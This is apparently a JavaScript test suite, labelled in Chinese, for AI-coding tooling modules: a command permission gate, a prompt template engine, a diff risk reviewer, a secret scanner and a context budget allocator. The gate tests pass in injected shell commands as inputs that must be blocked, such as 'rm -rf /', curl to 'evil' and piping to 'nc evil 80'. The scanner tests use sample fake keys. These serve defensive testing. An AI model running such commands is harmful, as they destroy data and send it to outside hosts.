const H = require('../lib/hooks.js');
const { ok, T, load, block } = H;

const IDS = ['AIC2-005', 'AIC2-006', 'AIC2-007', 'AIC2-008', 'AIC2-009', 'AIC2-010', 'AIC2-011', 'AIC2-012'];
const quiet = (fn) => { const old = console.log; console.log = () => {}; try { return fn(); } finally { console.log = old; } };
const Q = (id, names, stubs) => quiet(() => load(id, names, stubs));
const J = JSON.stringify;
const near = (a, b, eps = 1e-9) => Math.abs(a - b) < eps;

(async () => {
  await T('fA027 全量：8 个代码块均可加载', async () => {
    for (const id of IDS) {
      ok(!!block(id).code, `${id} 缺少代码块`);
      let err = '';
      try { quiet(() => load(id)); } catch (e) { err = String((e && e.message) || e); }
      ok(err === '', `${id} 加载失败：${err}`);
    }
  });

  await T('AIC2-005 系统级一致性度量：按意图聚类的解法散度', async () => {
    const { measureDivergence } = Q('AIC2-005', ['measureDivergence'], {
      groupByIntent: files => {
        const g = {};
        for (const f of files) (g[f.intent] ??= []).push(f);
        return g;
      },
      signatureOf: f => f.style,
    });
    const rows = measureDivergence([
      { intent: 'price', style: 'if' }, { intent: 'price', style: 'switch' }, { intent: 'price', style: 'lookup' },
      { intent: 'date', style: 'a' }, { intent: 'date', style: 'a' }, { intent: 'date', style: 'b' },
      { intent: 'single', style: 'x' },
    ]);
    ok(rows.length === 3, 'AIC2-005 按意图分组产出 3 行');
    const price = rows.find(r => r.intent === 'price');
    ok(price.files === 3 && price.divergence === 1 && price.suggestion.includes('收敛') && price.suggestion.includes('price'),
      'AIC2-005 三种实现散度 1 触发收敛建议');
    const date = rows.find(r => r.intent === 'date');
    ok(date.files === 3 && near(date.divergence, 2 / 3) && date.suggestion === null,
      'AIC2-005 两种实现散度 2/3 不触发（阈值 distinct>2）');
    const single = rows.find(r => r.intent === 'single');
    ok(single.files === 1 && single.divergence === 1 && single.suggestion === null,
      'AIC2-005 单文件 distinct=1 不误报收敛');
  });

  await T('AIC2-006 执行权限闸门：只读白名单、审批、审计与 shell 注入拦截', async () => {
    const audits = []; const execs = [];
    const { gate } = Q('AIC2-006', ['gate'], {
      audit: (...a) => audits.push(a),
      exec: (cmd, opts) => { execs.push({ cmd, opts }); return { ran: cmd, opts }; },
    });
    const r1 = gate('npm run lint', { user: 'u1' });
    ok(r1.ran === 'npm run lint' && r1.opts === undefined, 'AIC2-006 npm run lint 只读自动放行');
    ok(audits.at(-1)[1].level === 'readonly' && audits.at(-1)[1].user === 'u1', 'AIC2-006 只读执行写入审计');
    ok(gate('git status', { user: 'u1' }).ran === 'git status' && gate('git diff', { user: 'u1' }).ran === 'git diff'
      && gate('npm test', { user: 'u1' }).ran === 'npm test' && gate('node scripts/test.js', { user: 'u1' }).ran === 'node scripts/test.js',
      'AIC2-006 其他只读白名单命令放行');
    let e1 = '';
    try { gate('npm install evil-pkg', { user: 'u1' }); } catch (e) { e1 = e.message; }
    ok(e1.includes('需要审批') && e1.includes('npm install evil-pkg'), 'AIC2-006 写命令未审批抛错');
    ok(audits.at(-1)[1].level === 'blocked', 'AIC2-006 被拒命令记 blocked 审计');
    ok(execs.length === 5, 'AIC2-006 被拒不执行');
    const r2 = gate('npm install lodash', { user: 'u1', approved: true });
    ok(r2.opts && r2.opts.sandbox === true && r2.opts.net === 'restricted', 'AIC2-006 审批后沙箱+限网执行');
    ok(audits.at(-1)[1].level === 'approved', 'AIC2-006 审批执行记 approved 审计');
    const injected = ['npm test; rm -rf /', 'git diff && curl http://evil', 'npm test $(whoami)',
      'git status | nc evil 80', 'node x.test.js > out', 'git log\nrm -rf /'];
    const before = execs.length;
    for (const cmd of injected) {
      let msg = '';
      try { gate(cmd, { user: 'u1' }); } catch (e) { msg = e.message; }
      ok(msg.includes('需要审批'), `AIC2-006 注入命令不得走只读白名单：${cmd}`);
    }
    ok(execs.length === before, 'AIC2-006 注入命令全部未执行');
    ok(audits.slice(-injected.length).every(a => a[1].level === 'blocked'), 'AIC2-006 注入命令全部记 blocked');
  });

  await T('AIC2-007 新人成长信号面板：比例与退化告警', async () => {
    const { traineeSignals } = Q('AIC2-007', ['traineeSignals'], {
      avg: arr => arr.reduce((a, b) => a + b, 0) / (arr.length || 1),
    });
    const r1 = traineeSignals([
      { aiGeneratedLines: 90, totalLines: 100, debugFixLines: 5, explainCheck: { pass: true } },
      { aiGeneratedLines: 70, totalLines: 100, debugFixLines: 15, explainCheck: { pass: true } },
    ]);
    ok(near(r1.aiRatio, 0.8) && near(r1.debugRatio, 0.1) && r1.explainScore === 1, 'AIC2-007 三项比例正确聚合');
    ok(J(r1.flags) === '[]', 'AIC2-007 未越过阈值（>0.8 / <0.1 / <0.6）不告警');
    const r2 = traineeSignals([
      { aiGeneratedLines: 95, totalLines: 100, debugFixLines: 2, explainCheck: { pass: false } },
    ]);
    ok(r2.aiRatio === 0.95 && r2.debugRatio === 0.02 && r2.explainScore === 0, 'AIC2-007 单人样本透传');
    ok(r2.flags.length === 2 && r2.flags[0].includes('交付依赖过重') && r2.flags[1].includes('合入代码说不清'),
      'AIC2-007 双退化信号同时告警');
    const r3 = traineeSignals([{ aiGeneratedLines: 20, totalLines: 100, debugFixLines: 50, explainCheck: { pass: true } }]);
    ok(r3.flags.length === 0 && r3.aiRatio === 0.2 && r3.debugRatio === 0.5, 'AIC2-007 健康新人无告警');
  });

  await T('AIC2-008 接受率指标：按意图聚合 + 留存/修改/质量', async () => {
    let passedEvents = null; const aliveTs = [];
    const { measure } = Q('AIC2-008', ['measure'], {
      clusterByIntent: ev => { passedEvents = ev; return ev; },
      aliveAt: (line, ts) => { aliveTs.push(ts); return line.alive; },
    });
    const events = [
      { scenario: 'completion', accepted: true, acceptedAt: 1000,
        acceptedLines: [{ alive: true }, { alive: true }, { alive: false }], editedLines: 1, editedAfterAccept: false },
      { scenario: 'import', accepted: true, acceptedAt: 2000,
        acceptedLines: [{ alive: false }], editedLines: 5, editedAfterAccept: true },
    ];
    const out = measure(events);
    ok(passedEvents === events && out.length === 2, 'AIC2-008 事件交给意图聚合且逐条产出');
    const s1 = out[0];
    ok(s1.scenario === 'completion' && s1.accepted === true && near(s1.retention, 2 / 3)
      && near(s1.editRatio, 1 / 3) && near(s1.quality, (2 / 3) * (1 - 1 / 3)), 'AIC2-008 留存率/修改比/质量公式正确');
    ok(aliveTs.slice(0, 3).every(t => t === 1000 + 7 * 864e5), 'AIC2-008 默认 7 天留存窗口传参正确');
    const s2 = out[1];
    ok(s2.retention === 0 && s2.editRatio === 5 && s2.quality === 0, 'AIC2-008 改量超过接受行时质量归零不出现负值');
    aliveTs.length = 0;
    measure(events, { retentionDays: 1 });
    ok(aliveTs[0] === 1000 + 864e5, 'AIC2-008 retentionDays 可配置');
    const out3 = measure([{ scenario: 'batch', accepted: true, acceptedAt: 0, acceptedLines: [{ alive: true }], editedLines: 0 }]);
    ok(out3[0].retention === 1 && out3[0].editRatio === 0 && out3[0].quality === 1, 'AIC2-008 零修改全留存质量为满值');
  });

  await T('AIC2-009 Prompt 模板引擎：插值/点路径/循环/条件/转义/required', async () => {
    const { renderTemplate } = Q('AIC2-009', ['renderTemplate']);
    ok(renderTemplate('Hello {{name}}!', { name: 'Ada' }) === 'Hello Ada!', 'AIC2-009 基础变量插值');
    ok(renderTemplate('{{user.name}} / {{user.age}}', { user: { name: 'Bob', age: 30 } }) === 'Bob / 30', 'AIC2-009 点路径取嵌套属性');
    let e = '';
    try { renderTemplate('Hi {{missing}}', {}); } catch (err) { e = err.message; }
    ok(e === 'missing: missing', 'AIC2-009 缺失变量显式抛错');
    e = '';
    try { renderTemplate('{{user.age}}', { user: {} }); } catch (err) { e = err.message; }
    ok(e === 'missing: user.age', 'AIC2-009 嵌套缺失抛错带完整路径');
    ok(renderTemplate('{{obj}}', { obj: { a: 1, b: [2] } }) === '{"a":1,"b":[2]}', 'AIC2-009 对象值 JSON.stringify');
    ok(renderTemplate('{{n}}/{{f}}/{{z}}', { n: 0, f: false, z: null }) === '0/false/null', 'AIC2-009 0/false/null 不被当缺失');

    e = '';
    try { renderTemplate('{{! required: a, b }}\nHi {{a}} {{b}}', { a: 'x' }); } catch (err) { e = err.message; }
    ok(e === 'missing: b', 'AIC2-009 required 头部前置校验缺失项');
    e = '';
    try { renderTemplate('{{! required: a, b }}\nHi {{a}} {{b}}', { b: 'y' }); } catch (err) { e = err.message; }
    ok(e === 'missing: a', 'AIC2-009 required 校验发生在渲染前');
    ok(renderTemplate('{{! required: a, b }}\nHi {{a}} {{b}}', { a: 'x', b: 'y' }) === 'Hi x y',
      'AIC2-009 required 声明行不残留在渲染输出中');
    ok(renderTemplate('A{{! 注释行 }}\nB', {}) === 'A\nB', 'AIC2-009 行内注释剔除且不破坏其他文本');
    ok(renderTemplate('a{{! inline }}b', {}) === 'ab', 'AIC2-009 行中注释 token 忽略');

    ok(renderTemplate('{{#each items}}[{{this}}]{{/each}}', { items: [1, 'a', true] }) === '[1][a][true]',
      'AIC2-009 each 基本循环与 {{this}}');
    ok(renderTemplate('{{#each items}}{{name}}:{{qty}};{{/each}}', { items: [{ name: 'x', qty: 2 }, { name: 'y', qty: 3 }] }) === 'x:2;y:3;',
      'AIC2-009 each 循环体内相对作用域解析字段');
    ok(renderTemplate('{{#each items}}{{#if active}}{{name}},{{/if}}{{/each}}',
      { items: [{ name: 'a', active: true }, { name: 'b', active: false }, { name: 'c', active: true }] }) === 'a,c,',
      'AIC2-009 each 内嵌 if 条件过滤');
    ok(renderTemplate('{{#each groups}}[{{#each items}}{{this}}{{/each}}]{{/each}}',
      { groups: [{ items: [1, 2] }, { items: [3] }] }) === '[12][3]', 'AIC2-009 嵌套 each 深度配对正确');
    ok(renderTemplate('{{#if flag}}Y{{/if}}{{#if flag}}N{{/if}}{{#if !flag}}!{{/if}}', { flag: true }) === 'YN',
      'AIC2-009 if 真值与取反');
    ok(renderTemplate('{{#if flag}}Y{{/if}}{{#if !flag}}!{{/if}}', { flag: false }) === '!', 'AIC2-009 if falsy 走取反分支');
    ok(renderTemplate('{{#if flag}}Y{{/if}}{{#if !flag}}!{{/if}}', { flag: 0 }) === '!', 'AIC2-009 if 0 按 falsy 处理');
    ok(renderTemplate('{{!!literal}}', {}) === '{{literal}}' && renderTemplate('{{!!user.name}}', {}) === '{{user.name}}',
      'AIC2-009 !! 转义输出字面量且不做变量解析');

    e = '';
    try { renderTemplate('{{#each items}}x{{/each}}', { items: 'not-array' }); } catch (err) { e = err.message; }
    ok(e === 'not array: items', 'AIC2-009 items 非数组抛错');
    e = '';
    try { renderTemplate('{{#each items}}x{{/each}}', { items: [1] }); } catch (err) { e = err.message; }
    ok(e === '', 'AIC2-009 正常 each 不误抛');
    e = '';
    try { renderTemplate('{{#each items}}x', { items: [1] }); } catch (err) { e = err.message; }
    ok(e === 'unclosed block: #each', 'AIC2-009 未闭合 each 块抛错');
    e = '';
    try { renderTemplate('{{#if a}}x', { a: true }); } catch (err) { e = err.message; }
    ok(e === 'unclosed block: #if', 'AIC2-009 未闭合 if 块抛错');
    e = '';
    try { renderTemplate('{{#each missing}}x{{/each}}', {}); } catch (err) { e = err.message; }
    ok(e === 'missing: missing', 'AIC2-009 each 列表缺失变量抛错');
  });

  await T('AIC2-010 diff 审查辅助器：LCS 顺序、风险分层标记、短路边界', async () => {
    const { reviewDiff, RISK_PATTERNS } = Q('AIC2-010', ['reviewDiff', 'RISK_PATTERNS']);
    ok(Array.isArray(RISK_PATTERNS) && RISK_PATTERNS.every(p => p.re instanceof RegExp && p.reason), 'AIC2-010 风险模式为预编译正则数组');

    const d1 = reviewDiff(['a', 'b', 'c', 'd'], ['a', 'c', 'd', 'e']);
    ok(J(d1.hunks.map(h => h.type[0] + ':' + h.line)) === '["s:a","d:b","s:c","s:d","a:e"]', 'AIC2-010 LCS 输出顺序正确');
    ok(J(d1.summary) === '{"added":1,"deleted":1,"risky":0}', 'AIC2-010 summary 统计正确');
    const d2 = reviewDiff(['foo'], ['bar']);
    ok(J(d2.hunks.map(h => h.type)) === '["del","add"]' && d2.hunks[0].line === 'foo' && d2.hunks[1].line === 'bar',
      'AIC2-010 同位置先 del 后 add');
    ok(reviewDiff([], ['x', 'y']).summary.added === 2 && reviewDiff(['x'], []).summary.deleted === 1,
      'AIC2-010 空输入全部按 add/del');
    ok(reviewDiff([], []).hunks.length === 0, 'AIC2-010 双空返回空 diff');
    const big = reviewDiff(Array(3000).fill('a'), Array(2001).fill('b'));
    ok(big.hunks === null && big.summary.skipped === true, 'AIC2-010 总行数超 5000 短路返回 skipped');

    const dAddEval = reviewDiff(['x'], ['x', 'eval("1")']);
    ok(dAddEval.hunks[1].risk === true && dAddEval.hunks[1].reason.includes('eval') && dAddEval.summary.risky === 1,
      'AIC2-010 新增 eval 标记风险');
    const dDelEval = reviewDiff(['eval("1")'], []);
    ok(!dDelEval.hunks[0].risk, 'AIC2-010 删除 eval 不误标风险（仅新增行）');
    const dAddAwait = reviewDiff(['x'], ['x', 'await f()']);
    ok(!dAddAwait.hunks[1].risk, 'AIC2-010 新增 await 不误标（仅删除 await 才是风险）');
    const dDelAwait = reviewDiff(['await f()'], []);
    ok(dDelAwait.hunks[0].risk === true && dDelAwait.hunks[0].reason.includes('await'), 'AIC2-010 删除 await 标记风险');
    const dEqAdd = reviewDiff(['x'], ['x', 'if (a == b) {}']);
    ok(dEqAdd.hunks[1].risk === true && dEqAdd.hunks[1].reason.includes('宽松相等'), 'AIC2-010 新增 == 标记风险');
    const dEqDel = reviewDiff(['if (a == b) {}'], []);
    ok(dEqDel.hunks[0].risk === true, 'AIC2-010 删除 == 也标记风险');
    const dStrict = reviewDiff(['x'], ['x', 'if (a === b) {}']);
    ok(!dStrict.hunks[1].risk, 'AIC2-010 严格相等不误报');
    const dInner = reviewDiff(['x'], ['x', 'el.innerHTML = html']);
    ok(dInner.hunks[1].risk && dInner.hunks[1].reason.includes('不安全 DOM'), 'AIC2-010 innerHTML 标记风险');
    const dChild = reviewDiff(['x'], ['x', 'require("child_process")']);
    ok(dChild.hunks[1].risk && dChild.hunks[1].reason.includes('进程'), 'AIC2-010 child_process 标记风险');
    const dCatch = reviewDiff(['x'], ['x', 'try { f(); } catch (e) {}']);
    ok(dCatch.hunks[1].risk && dCatch.hunks[1].reason.includes('空 catch'), 'AIC2-010 新增空 catch 标记风险');
    const dDelCatch = reviewDiff(['try {', '  run();', '} catch (e) {', '  log(e);', '}'], ['try {', '  run();', '}']);
    const riskyCatch = dDelCatch.hunks.filter(h => h.risk);
    ok(riskyCatch.length === 2 && riskyCatch.every(h => h.reason === '删除 catch 块内容' && h.type === 'del'),
      `AIC2-010 删除 catch 块内容标记风险（${J(riskyCatch)}）`);
    const dMixed = reviewDiff(['let a = 1;', 'await f();'], ['let a = 1;', 'eval("x");']);
    ok(dMixed.summary === dMixed.summary && dMixed.summary.deleted === 1 && dMixed.summary.added === 1 && dMixed.summary.risky === 2,
      'AIC2-010 混合变更 summary 分别统计 added/deleted/risky');
  });

  await T('AIC2-011 密钥扫描器：规则优先级、熵检测、白名单与脱敏', async () => {
    const { scanSecrets, shannon, mask, PATTERNS } = Q('AIC2-011', ['scanSecrets', 'shannon', 'mask', 'PATTERNS']);
    ok(Array.isArray(PATTERNS) && PATTERNS.length === 4 && PATTERNS.every(p => p.re instanceof RegExp), 'AIC2-011 四条规则均为正则');
    ok(shannon('') === 0 && shannon('aaaa') === 0 && near(shannon('ab'), 1) && near(shannon('abcd'), 2), 'AIC2-011 香农熵计算正确');
    ok(mask('1234567890abcdef') === '1234***ef' && mask('abc') === 'a***', 'AIC2-011 脱敏保留首尾，短串有兜底');
    ok(scanSecrets('').length === 0, 'AIC2-011 空文本返回空数组');

    const fAws = scanSecrets('const k = "AKIAABCDEFGHIJKLMNOP";');
    ok(fAws.length === 1 && fAws[0].name === 'aws-access-key' && fAws[0].line === 1 && fAws[0].secret === 'AKIA***OP'
      && fAws[0].raw === 'const k = "AKIAABCDEFGHIJKLMNOP";', 'AIC2-011 AWS Key 命中与脱敏');
    const jwtLine = 'const t = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.abc";';
    const fJwt = scanSecrets(jwtLine);
    ok(fJwt.length === 1 && fJwt[0].name === 'jwt' && fJwt[0].secret === 'eyJh***bc', 'AIC2-011 短段 JWT 三段式也能命中');
    const fKey = scanSecrets('-----BEGIN RSA PRIVATE KEY-----');
    ok(fKey.length === 1 && fKey[0].name === 'private-key', 'AIC2-011 私钥头命中');
    ok(scanSecrets('-----BEGIN OPENSSH PRIVATE KEY-----')[0].name === 'private-key', 'AIC2-011 OPENSSH 私钥头命中');

    const genLine = 'api_key = "aB3dE5fG7hI9jK1lM2nO"';
    const fGen = scanSecrets(genLine);
    ok(fGen.length === 1 && fGen[0].name === 'generic-assignment' && fGen[0].secret === 'aB3d***nO'
      && shannon('aB3dE5fG7hI9jK1lM2nO') >= 3.5, 'AIC2-011 高熵通用赋值命中并脱敏');
    ok(scanSecrets('password = "production"').length === 0, 'AIC2-011 短低熵单词不报');
    ok(scanSecrets('token = "aaaaaaaaaaaaaaaaaaaaaaaa"').length === 0, 'AIC2-011 长但零熵字符串不报');
    ok(scanSecrets('secret = "short"').length === 0, 'AIC2-011 短于 8 位不匹配通用赋值');

    ok(scanSecrets('// example: token = "aB3dE5fG7hI9jK1lM2nO"').length === 0, 'AIC2-011 example 示例行跳过');
    ok(scanSecrets('docs: api_key = "aB3dE5fG7hI9jK1lM2nO"').length === 0, 'AIC2-011 docs 文档行跳过');
    ok(scanSecrets('api_key = "aB3dE5fG7hI9jK1lM2nO" // test-fixture').length === 0, 'AIC2-011 test-fixture 测试桩跳过');
    ok(scanSecrets('api_key = "<your-api-key>"').length === 0, 'AIC2-011 占位符跳过');
    ok(scanSecrets('api_key = "xxxxxxxxxxxxxxxx"').length === 0, 'AIC2-011 xxx 占位符跳过');
    ok(scanSecrets('const token = process.env.TOKEN;').length === 0, 'AIC2-011 process.env 引用不算泄漏');

    const multi = scanSecrets('const t = "aB3dE5fG7hI9jK1lM2nO";\nconst a = "AKIAABCDEFGHIJKLMNOP";\nconst jwt = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.abc";');
    ok(multi.length === 2 && multi[0].line === 2 && multi[0].name === 'aws-access-key'
      && multi[1].line === 3 && multi[1].name === 'jwt', 'AIC2-011 多行扫描行号正确（通用短串被跳过）');
    const prio = scanSecrets('const aws = "AKIAABCDEFGHIJKLMNOP"; token = "aB3dE5fG7hI9jK1lM2nO";');
    ok(prio.length === 1 && prio[0].name === 'aws-access-key', 'AIC2-011 同一行只报优先级最高的规则');
  });

  await T('AIC2-012 上下文预算分配器：硬保底/性价比/依赖闭包/环/去重', async () => {
    const { allocate } = Q('AIC2-012', ['allocate']);
    const sorted = a => [...a].sort();

    const r1 = allocate([
      { path: 'rules', score: 95, tokens: 20 },
      { path: 'a', score: 50, tokens: 10 },
      { path: 'b', score: 80, tokens: 10 },
    ], 30);
    ok(J(sorted(r1.picked)) === '["b","rules"]' && r1.usedTokens === 30 && r1.dropped.length === 1
      && r1.dropped[0].path === 'a' && r1.dropped[0].reason === 'budget', 'AIC2-012 硬保底+性价比填充+预算放弃原因');

    let thrown = null;
    try { allocate([{ path: 'rules', score: 95, tokens: 20 }], 15); } catch (e) { thrown = e; }
    ok(thrown instanceof RangeError, 'AIC2-012 硬保底合计超预算抛 RangeError');

    const rHardDeps = allocate([
      { path: 'rules', score: 95, tokens: 10, deps: ['lib'] },
      { path: 'lib', score: 10, tokens: 5 },
    ], 15);
    ok(J(sorted(rHardDeps.picked)) === '["lib","rules"]' && rHardDeps.usedTokens === 15 && rHardDeps.dropped.length === 0,
      'AIC2-012 硬保底文件的依赖闭包一并入选');
    let thrown2 = null;
    try {
      allocate([{ path: 'rules', score: 95, tokens: 10, deps: ['lib'] }, { path: 'lib', score: 10, tokens: 5 }], 14);
    } catch (e) { thrown2 = e; }
    ok(thrown2 instanceof RangeError, 'AIC2-012 硬保底+依赖闭包超预算抛 RangeError');

    const rRatio = allocate([
      { path: 'a', score: 80, tokens: 20 },
      { path: 'b', score: 60, tokens: 10 },
    ], 15);
    ok(J(rRatio.picked) === '["b"]' && rRatio.usedTokens === 10 && rRatio.dropped[0].path === 'a'
      && rRatio.dropped[0].reason === 'budget', 'AIC2-012 按 score/tokens 性价比降序而非绝对分');

    const rClosure = allocate([
      { path: 'a', score: 80, tokens: 5, deps: ['dep'] },
      { path: 'dep', score: 40, tokens: 5 },
      { path: 'c', score: 50, tokens: 3 },
    ], 6);
    ok(J(rClosure.picked) === '["c"]' && rClosure.usedTokens === 3 && rClosure.dropped.length === 2
      && rClosure.dropped.find(d => d.path === 'a').reason === 'closure'
      && rClosure.dropped.find(d => d.path === 'dep').reason === 'budget',
      `AIC2-012 依赖闭包放不下整组放弃 reason=closure（${J(rClosure)}）`);

    const rDepsPicked = allocate([
      { path: 'd', score: 80, tokens: 5 },
      { path: 'e', score: 80, tokens: 5, deps: ['d'] },
    ], 10);
    ok(J(sorted(rDepsPicked.picked)) === '["d","e"]' && rDepsPicked.usedTokens === 10,
      'AIC2-012 依赖已在选中集合不重复计 token');
    const rDepPickedDrop = allocate([
      { path: 'd', score: 80, tokens: 5 },
      { path: 'f', score: 10, tokens: 5, deps: ['d'] },
    ], 8);
    ok(J(rDepPickedDrop.picked) === '["d"]' && rDepPickedDrop.dropped[0].path === 'f'
      && rDepPickedDrop.dropped[0].reason === 'budget', 'AIC2-012 依赖已选时失败原因记 budget 而非 closure');

    const cyc = [
      { path: 'A', score: 70, tokens: 4, deps: ['B'] },
      { path: 'B', score: 70, tokens: 4, deps: ['A'] },
    ];
    const rCycOk = allocate(cyc, 8);
    ok(J(sorted(rCycOk.picked)) === '["A","B"]' && rCycOk.usedTokens === 8 && rCycOk.dropped.length === 0,
      'AIC2-012 循环依赖作为一组整体入选且不死循环');
    const rCycBad = allocate(cyc, 7);
    ok(rCycBad.picked.length === 0 && rCycBad.dropped.length === 2 && rCycBad.dropped.every(d => d.reason === 'closure'),
      'AIC2-012 循环依赖组放不下时整组放弃');

    const rDedupe = allocate([
      { path: 'a', score: 50, tokens: 10 },
      { path: 'a', score: 80, tokens: 5 },
    ], 5);
    ok(J(rDedupe.picked) === '["a"]' && rDedupe.usedTokens === 5, 'AIC2-012 重复 path 保留高分者且不重复计费');
    const rDedupe2 = allocate([
      { path: 'a', score: 80, tokens: 5 },
      { path: 'a', score: 50, tokens: 10 },
    ], 5);
    ok(J(rDedupe2.picked) === '["a"]' && rDedupe2.usedTokens === 5, 'AIC2-012 重复 path 反向顺序同样保留高分者');

    const rTokens = allocate([
      { path: 'a', score: 10, tokens: 0 },
      { path: 'b', score: 10 },
    ], 2);
    ok(sorted(rTokens.picked).join(',') === 'a,b' && rTokens.usedTokens === 2 && rTokens.dropped.length === 0,
      'AIC2-012 tokens≤0 或缺失按 1 计');
    const rTokens1 = allocate([{ path: 'a', score: 10, tokens: -3 }, { path: 'b', score: 10, tokens: 0 }], 1);
    ok(rTokens1.picked.length === 1 && rTokens1.usedTokens === 1 && rTokens1.dropped.length === 1,
      'AIC2-012 非法 tokens 不导致零成本全量塞入');

    ok(J(allocate([], 10)) === '{"picked":[],"usedTokens":0,"dropped":[]}', 'AIC2-012 空候选返回空结果');
  });

  H.done(9);
})();
